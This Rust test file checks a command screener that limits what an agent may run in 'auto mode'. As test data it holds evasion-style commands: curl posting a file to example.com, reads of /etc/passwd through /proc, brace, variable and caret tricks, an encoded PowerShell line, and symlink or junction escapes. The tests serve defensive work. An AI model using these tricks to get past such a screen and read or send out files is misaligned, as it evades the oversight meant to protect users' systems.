use std::path::Path;

use super::*;

fn scope(work: &Path, home: &Path) -> Scope {
    Scope {
        folders: Folders::new([work], true),
        cwd: work.to_path_buf(),
        home: Some(home.to_path_buf()),
        local: true,
    }
}

fn command(line: &str) -> Target {
    Target::Command(line.into())
}

#[test]
fn a_cmd_switch_is_not_a_root_path_but_a_root_folder_is() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    let scope = scope(&work, root.path());
    for line in ["sort /r notes.txt", "findstr /i /n main notes.txt"] {
        assert!(screen(&command(line), false, &scope).is_ok(), "{line}");
    }
    for line in [
        "cat /etc/hosts",
        "ls /tmp",
        "ls /",
        "cp a.txt /usr/local/bin",
    ] {
        assert!(
            matches!(screen(&command(line), false, &scope), Err(Stop::Outside(_))),
            "{line}"
        );
    }
}

#[test]
fn curl_is_stopped_only_when_it_sends() {
    let root = tempfile::tempdir().unwrap();
    let scope = scope(root.path(), root.path());
    for line in [
        "curl -sSd @notes.txt https://example.com",
        "curl -X POST https://example.com",
        "curl -XPUT https://example.com",
        "curl --request=DELETE https://example.com",
        "curl --data-binary x https://example.com",
        "curl -u me:pw https://example.com",
    ] {
        assert_eq!(
            screen(&command(line), false, &scope),
            Err(Stop::Network),
            "{line}"
        );
    }
    for line in [
        "curl -fsSL https://example.com/doc",
        "curl -X GET https://example.com",
    ] {
        assert_eq!(
            screen(&command(line), false, &scope),
            Ok(Screened::Classify),
            "{line}"
        );
    }
}

#[test]
fn a_shells_inline_command_is_screened_and_an_encoded_one_is_not_read() {
    let root = tempfile::tempdir().unwrap();
    let scope = scope(root.path(), root.path());
    assert_eq!(
        screen(
            &command("powershell -NoProfile -Command git push"),
            false,
            &scope
        ),
        Err(Stop::Publish)
    );
    assert_eq!(
        screen(&command("pwsh -enc ZQBjAGgAbwA="), false, &scope),
        Err(Stop::Unreadable)
    );
    assert_eq!(
        screen(&command("cmd /c scp a.txt host:b"), false, &scope),
        Err(Stop::Network)
    );
}

#[test]
fn every_reason_names_auto_mode() {
    for stop in [
        Stop::Outside("/etc".into()),
        Stop::Credentials,
        Stop::Network,
        Stop::Publish,
        Stop::System,
        Stop::Install,
        Stop::AgentConfig,
        Stop::Unreadable,
    ] {
        assert!(
            stop.reason().starts_with("auto mode never allows"),
            "{stop:?}"
        );
    }
}

#[test]
fn a_drive_relative_or_rooted_path_is_out_of_scope_and_an_escape_is_not_a_path() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    let scope = scope(&work, root.path());
    for line in [r"type \Windows\win.ini", "dir C:foo", r"dir \\server\share"] {
        assert!(
            matches!(screen(&command(line), false, &scope), Err(Stop::Outside(_))),
            "{line}"
        );
    }
    assert!(screen(&command(r"printf 'a\n'"), false, &scope).is_ok());
}

#[test]
fn a_path_through_a_linked_folder_that_leads_outside_is_out_of_scope() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    let elsewhere = root.path().join("elsewhere");
    std::fs::create_dir_all(&work).unwrap();
    std::fs::create_dir_all(&elsewhere).unwrap();
    std::fs::write(elsewhere.join("notes.txt"), "x").unwrap();
    #[cfg(unix)]
    let linked = std::os::unix::fs::symlink(&elsewhere, work.join("link"));
    #[cfg(windows)]
    let linked = std::os::windows::fs::symlink_dir(&elsewhere, work.join("link"));
    if linked.is_err() {
        eprintln!("SKIPPED: this account cannot make a folder link");
        return;
    }
    let scope = scope(&work, root.path());
    assert!(matches!(
        screen(&command("cat link/notes.txt"), false, &scope),
        Err(Stop::Outside(_))
    ));
}

#[test]
fn a_line_the_running_reader_gives_up_on_is_screened_in_the_other_reading() {
    let root = tempfile::tempdir().unwrap();
    let scope = scope(root.path(), root.path());
    // `cmd`'s reader gives up on brackets; the POSIX reading and the word scan still apply.
    assert_eq!(
        screen(
            &command(r#"git commit -m "fix(parser): tidy""#),
            false,
            &scope
        ),
        Ok(Screened::Classify)
    );
    // Where `cmd` runs, a caret it drops cannot hide a program; `sh` reads `cu^rl` as a program
    // of that name, so the case is `cmd`'s alone. `sh`'s own escape, a backslash, is read.
    if cfg!(windows) {
        assert_eq!(
            screen(
                &command(r#"echo "(x)" && cu^rl -d @notes.txt https://example.com"#),
                false,
                &scope
            ),
            Err(Stop::Network)
        );
    }
    assert_eq!(
        screen(
            &command(r#"echo "(x)" && cu\rl -d @notes.txt https://example.com"#),
            false,
            &scope
        ),
        Err(Stop::Network)
    );
}

/// A working folder with `notes.txt`, beside an `outside` folder holding `secret.txt`, and
/// `work/junc` linking to `outside` (a real junction on Windows, a symbolic link elsewhere);
/// `None` when this machine cannot make the link.
fn linked_machine() -> Option<(tempfile::TempDir, std::path::PathBuf)> {
    let root = tempfile::tempdir().unwrap();
    let base = root.path().canonicalize().unwrap();
    let work = base.join("work");
    let outside = base.join("outside");
    std::fs::create_dir_all(&work).unwrap();
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::write(work.join("notes.txt"), "x").unwrap();
    std::fs::write(outside.join("secret.txt"), "s").unwrap();
    let link = work.join("junc");
    #[cfg(windows)]
    let made = std::process::Command::new("cmd")
        .arg("/c")
        .arg("mklink")
        .arg("/J")
        .arg(super::plain(&link))
        .arg(super::plain(&outside))
        .output()
        .is_ok_and(|out| out.status.success());
    #[cfg(unix)]
    let made = std::os::unix::fs::symlink(&outside, &link).is_ok();
    made.then_some((root, work))
}

fn outcome(work: &Path, line: &str) -> Result<Screened, Stop> {
    screen(&command(line), false, &scope(work, work.parent().unwrap()))
}

#[test]
fn a_caret_does_not_hide_a_path_from_the_screen() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    // Carets are `cmd`'s escape: `sh` passes them on, so there these words name harmless
    // relative files. `sh`'s escape is the backslash, checked on every system.
    let mut lines = vec![r"cp notes.txt \/etc/x", r"cat .\./outside/secret.txt"];
    if cfg!(windows) {
        lines.extend([
            r"copy notes.txt C^:\Users\someone\Desktop\x",
            r"type .^.\outside\secret.txt",
            r"dir C^:\",
            r"type C^:^\Windows^\win.ini",
        ]);
    }
    for line in lines {
        assert!(
            matches!(outcome(&work, line), Err(Stop::Outside(_))),
            "{line}: {:?}",
            outcome(&work, line)
        );
    }
}

#[test]
fn a_word_holding_a_variable_the_screen_cannot_resolve_is_not_read() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(work.join("src")).unwrap();
    let mut lines = vec![
        "cp notes.txt $TEMP",
        "ls ${X}/y",
        "cat $(echo /etc/passwd)",
        r"type $env:TEMP\x",
        "echo \"$GIT_DIR\"",
    ];
    if cfg!(windows) {
        lines.extend([
            "dir %HOMEDRIVE%%HOMEPATH%",
            "dir %CD:~0,3%",
            "copy notes.txt %TEMP%",
            "mklink /J j2 %TEMP%",
            "dir !X!",
        ]);
    }
    for line in lines {
        assert!(
            outcome(&work, line).is_err(),
            "{line}: {:?}",
            outcome(&work, line)
        );
    }
    // A known variable that names the working directory, and a literal in single quotes.
    assert!(outcome(&work, "ls $PWD/src").is_ok());
    assert!(outcome(&work, "echo 'costs $5'").is_ok());
}

#[test]
fn a_new_file_under_a_link_that_leads_outside_is_out_of_scope() {
    let Some((_root, work)) = linked_machine() else {
        eprintln!("SKIPPED: this account cannot make a folder link");
        return;
    };
    let mut lines = vec![
        "cp notes.txt junc/new.txt",
        "echo x > junc/new.txt",
        "cat junc/secret.txt",
        "cp notes.txt ./junc/sub/new.txt",
    ];
    // A backslash separates folders only where `cmd` runs; `sh` reads `junc\new.txt` as the
    // file `juncnew.txt` in the working folder.
    if cfg!(windows) {
        lines.extend([r"copy notes.txt junc\new.txt", r"echo x > junc\new.txt"]);
    }
    for line in lines {
        assert!(
            matches!(outcome(&work, line), Err(Stop::Outside(_))),
            "{line}: {:?}",
            outcome(&work, line)
        );
    }
    let path = Target::Path {
        absolute: work
            .join("junc/new.txt")
            .display()
            .to_string()
            .replace('\\', "/"),
        relative: None,
    };
    assert!(matches!(
        screen(&path, false, &scope(&work, work.parent().unwrap())),
        Err(Stop::Outside(_))
    ));
}

#[test]
fn creating_a_link_or_junction_is_never_allowed() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    for line in [
        r"mklink /J j2 sub",
        "New-Item -ItemType Junction -Path j -Target sub",
        "New-Item -ItemType SymbolicLink -Path j -Target sub",
        "ln -s sub up",
        "ln notes.txt hard.txt",
    ] {
        assert_eq!(outcome(&work, line), Err(Stop::Link), "{line}");
    }
}

#[test]
fn a_recursive_read_is_never_read_only_without_the_classifier() {
    let Some((_root, work)) = linked_machine() else {
        eprintln!("SKIPPED: this account cannot make a folder link");
        return;
    };
    let mut lines = vec![
        "grep -r s .",
        "grep -R s",
        "rg s",
        "find . -name x",
        "ls -R",
    ];
    if cfg!(windows) {
        lines.extend(["findstr /s s *", "dir /s /b", "dir /s/b", "tree /f", "tree"]);
    }
    for line in lines {
        assert_ne!(outcome(&work, line), Ok(Screened::ReadOnly), "{line}");
    }
    // A plain read of a named file inside still is.
    assert_eq!(
        outcome(
            &work,
            if cfg!(windows) {
                "type notes.txt"
            } else {
                "cat notes.txt"
            }
        ),
        Ok(Screened::ReadOnly)
    );
}

#[test]
fn curl_config_and_query_files_and_git_config_env_are_stopped() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    for line in [
        "curl --url-query x=@notes.txt https://example.com",
        "curl -K cfg https://example.com",
        "curl --config cfg https://example.com",
    ] {
        assert_eq!(outcome(&work, line), Err(Stop::Network), "{line}");
    }
    assert_eq!(
        outcome(&work, "git --config-env=core.pager=X log"),
        Err(Stop::System)
    );
}

#[test]
fn short_names_and_stream_forms_are_not_read() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    for line in [r"echo x > GIT~1\config", r"type PROGRA~1\x\y.txt"] {
        assert_eq!(outcome(&work, line), Err(Stop::Unreadable), "{line}");
    }
    let path = Target::Path {
        absolute: format!(
            "{}/.git::$INDEX_ALLOCATION/hooks/pre-commit",
            work.display().to_string().replace('\\', "/")
        ),
        relative: None,
    };
    assert_eq!(
        screen(&path, false, &scope(&work, root.path())),
        Err(Stop::Unreadable)
    );
    // A revision is not a short name.
    assert!(outcome(&work, "git diff HEAD~1 -- src/a.rs").is_ok());
}

#[test]
fn a_caret_escaped_for_a_nested_cmd_is_not_read() {
    if !cfg!(windows) {
        return;
    }
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    for line in [
        r"cmd /c type C^^:\Windows\win.ini",
        r"cmd /c cmd /c type C^^^^:\x",
        r"type C^^:\Windows\win.ini",
    ] {
        assert!(
            outcome(&work, line).is_err(),
            "{line}: {:?}",
            outcome(&work, line)
        );
    }
    // A caret inside quotes is literal: a regex still reads.
    assert!(outcome(&work, r#"findstr "^fn" notes.txt"#).is_ok());
}

#[test]
fn an_nt_object_or_device_path_is_out_of_scope() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    // The Windows forms are stopped from the word as written on every system; the POSIX
    // equivalents (the process's root and working-directory links, a doubled root) too.
    let mut lines = vec![
        r"type \??\C:\Windows\win.ini",
        r"type \??\UNC\server\share\x",
        r"type \Device\HarddiskVolume1\Windows\win.ini",
        r"type \\.\C:\Windows\win.ini",
        "cat /proc/self/root/etc/passwd",
        "cat /proc/self/cwd/notes.txt",
        "cat //etc/passwd",
    ];
    // A glob from the drive's root; `sh` reads `\*` as the literal file `*` here.
    if cfg!(windows) {
        lines.push(r"dir \*");
    }
    for line in lines {
        assert!(
            matches!(outcome(&work, line), Err(Stop::Outside(_))),
            "{line}: {:?}",
            outcome(&work, line)
        );
    }
}

#[test]
fn npm_link_without_a_package_installs_globally() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    assert_eq!(outcome(&work, "npm link"), Err(Stop::Install));
    assert!(outcome(&work, "npm link ../lib").is_err());
    assert_eq!(outcome(&work, "npm link local-pkg"), Ok(Screened::Classify));
}

#[test]
fn a_wildcard_that_can_spell_dot_dot_is_not_read() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    for line in [
        "cat .?/outside/secret.txt",
        "cat .[.]/outside/secret.txt",
        "cat .*/outside/secret.txt",
        "ls .?",
        "cat src/[.]x/y",
    ] {
        assert_eq!(outcome(&work, line), Err(Stop::Unreadable), "{line}");
    }
    // Quoted, the same text is a literal pattern for the program (a regex, a find name).
    for line in ["grep '.*' notes.txt", "find . -name '.*'"] {
        assert!(
            outcome(&work, line).is_ok(),
            "{line}: {:?}",
            outcome(&work, line)
        );
    }
}

#[test]
fn a_wildcard_through_a_link_that_leads_outside_is_out_of_scope() {
    let Some((_root, work)) = linked_machine() else {
        eprintln!("SKIPPED: this account cannot make a folder link");
        return;
    };
    std::fs::create_dir_all(work.join("src/a")).unwrap();
    std::fs::create_dir_all(work.join("src/b")).unwrap();
    std::fs::write(work.join("src/a/mod.rs"), "x").unwrap();
    std::fs::write(work.join("src/b/mod.rs"), "x").unwrap();
    for line in [
        "cat ju*/secret.txt",
        "cat j?nc/secret.txt",
        "ls ju*",
        "cat *c/secret.txt",
    ] {
        assert!(
            matches!(outcome(&work, line), Err(Stop::Outside(_))),
            "{line}: {:?}",
            outcome(&work, line)
        );
    }
    // Wildcards whose every match stays inside are read as before.
    for line in [
        "cat src/*/mod.rs",
        "ls src/?/mod.rs",
        "wc -l src/[ab]/mod.rs",
    ] {
        assert!(
            outcome(&work, line).is_ok(),
            "{line}: {:?}",
            outcome(&work, line)
        );
    }
}

#[test]
fn a_brace_expansion_is_not_read() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    for line in [
        "cat {/etc,x}/passwd",
        "cat {,/}etc/passwd",
        "cp notes.txt {/tmp/x,y}",
        "cat x{a,{b,/c}}",
        "touch f{1..3}",
        r#"cat {"a",/etc}/passwd"#,
    ] {
        assert_eq!(outcome(&work, line), Err(Stop::Unreadable), "{line}");
    }
    assert!(forms::brace_expansion("x{a,{b,/c}}"));
    assert!(!forms::brace_expansion("'{a,b}'"));
    // Quoted braces, and braces without a list or a range, are literal words.
    for line in [
        "echo '{/etc,x}'",
        r#"echo "{a,b}""#,
        "find . -name x -exec echo {} ;",
        "git show HEAD@{1}",
    ] {
        assert!(
            outcome(&work, line).is_ok(),
            "{line}: {:?}",
            outcome(&work, line)
        );
    }
}

#[test]
fn tilde_ansi_c_quoting_and_variable_defaults_are_not_read_as_plain_words() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    // Another account's home, and the old or current directory by tilde.
    for line in ["cat ~root/x", "ls ~+", "ls ~-", "cp notes.txt ~-/x"] {
        assert!(
            matches!(outcome(&work, line), Err(Stop::Outside(_))),
            "{line}: {:?}",
            outcome(&work, line)
        );
    }
    // ANSI-C and locale quoting, a default inside a variable, and a variable a single quote
    // inside double quotes does not hide.
    for line in [
        "cat $'..'/x",
        r"cat $'\x2fetc\x2fpasswd'",
        r#"cat $"/etc/passwd""#,
        "cat ${VAR:-/etc}/passwd",
        "cat ${VAR:=..}/x",
        r#"cat "'"$X"#,
    ] {
        // Unreadable from the POSIX reading; where only another reading parses the line, its
        // own path check may stop it first as Outside. Either way it never runs unasked.
        assert!(
            matches!(
                outcome(&work, line),
                Err(Stop::Unreadable | Stop::Outside(_))
            ),
            "{line}: {:?}",
            outcome(&work, line)
        );
    }
    assert!(forms::unknown_variable("$'..'", true, false));
    assert!(forms::unknown_variable(r#""'"$X"#, true, false));
}

#[test]
fn a_line_the_posix_reader_gives_up_on_is_read_for_variables_before_programs() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    let scope = scope(&work, root.path());
    // Where `sh` runs a line its reader gave up on, a `$` word is rewritten by the shell: it
    // names no program (the last folder of `${VAR:-/etc}/passwd` is not the `passwd` tool), and
    // the line is not read, on every system the screen runs on.
    for line in ["cat ${VAR:-/etc}/passwd", "cat $X/passwd", "ls ${A}"] {
        assert!(
            matches!(
                fallback_words(line, &scope, 0, Dialect::Posix),
                Err(Stop::Unreadable)
            ),
            "{line}: {:?}",
            fallback_words(line, &scope, 0, Dialect::Posix)
        );
    }
    // Where `cmd` runs it, `$` is literal and `%NAME%` is the variable.
    assert!(matches!(
        fallback_words("type %SECRET%\\x", &scope, 0, Dialect::Cmd),
        Err(Stop::Unreadable)
    ));
    // A listed program is still stopped when no variable hides it.
    assert!(matches!(
        fallback_words("x ( passwd )", &scope, 0, Dialect::Posix),
        Err(Stop::System)
    ));
}

#[test]
fn a_plain_edit_is_inside_the_folders_and_nothing_runs_it_by_itself() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    let work = root.join("work");
    std::fs::create_dir_all(&work).unwrap();
    let here = scope(&work, &root);
    let edit = |path: &Path| Target::Path {
        absolute: path.to_string_lossy().replace('\\', "/"),
        relative: None,
    };
    for name in ["src/new.rs", "README.md", "github/notes.md"] {
        assert!(plain_edit(&edit(&work.join(name)), &here), "{name}");
    }
    for name in [
        ".github/workflows/ci.yml",
        ".GitHub/workflows/ci.yml",
        ".vscode/tasks.json",
        ".husky/pre-commit",
        ".npmrc",
        ".lefthook.yml",
        "lefthook.yaml",
        ".travis.yml",
        "bitbucket-pipelines.yml",
        ".git/config",
        ".claude/settings.json",
        ".imperium/config.toml",
    ] {
        assert!(!plain_edit(&edit(&work.join(name)), &here), "{name}");
    }
    assert!(!plain_edit(&edit(&root.join("outside.txt")), &here));
    assert!(!plain_edit(&command("touch a.txt"), &here));
    // A path that cannot be resolved here (a remote runtime's) is left to the classifier.
    let remote = Scope {
        local: false,
        ..here
    };
    assert!(!plain_edit(&edit(&work.join("src/new.rs")), &remote));
}
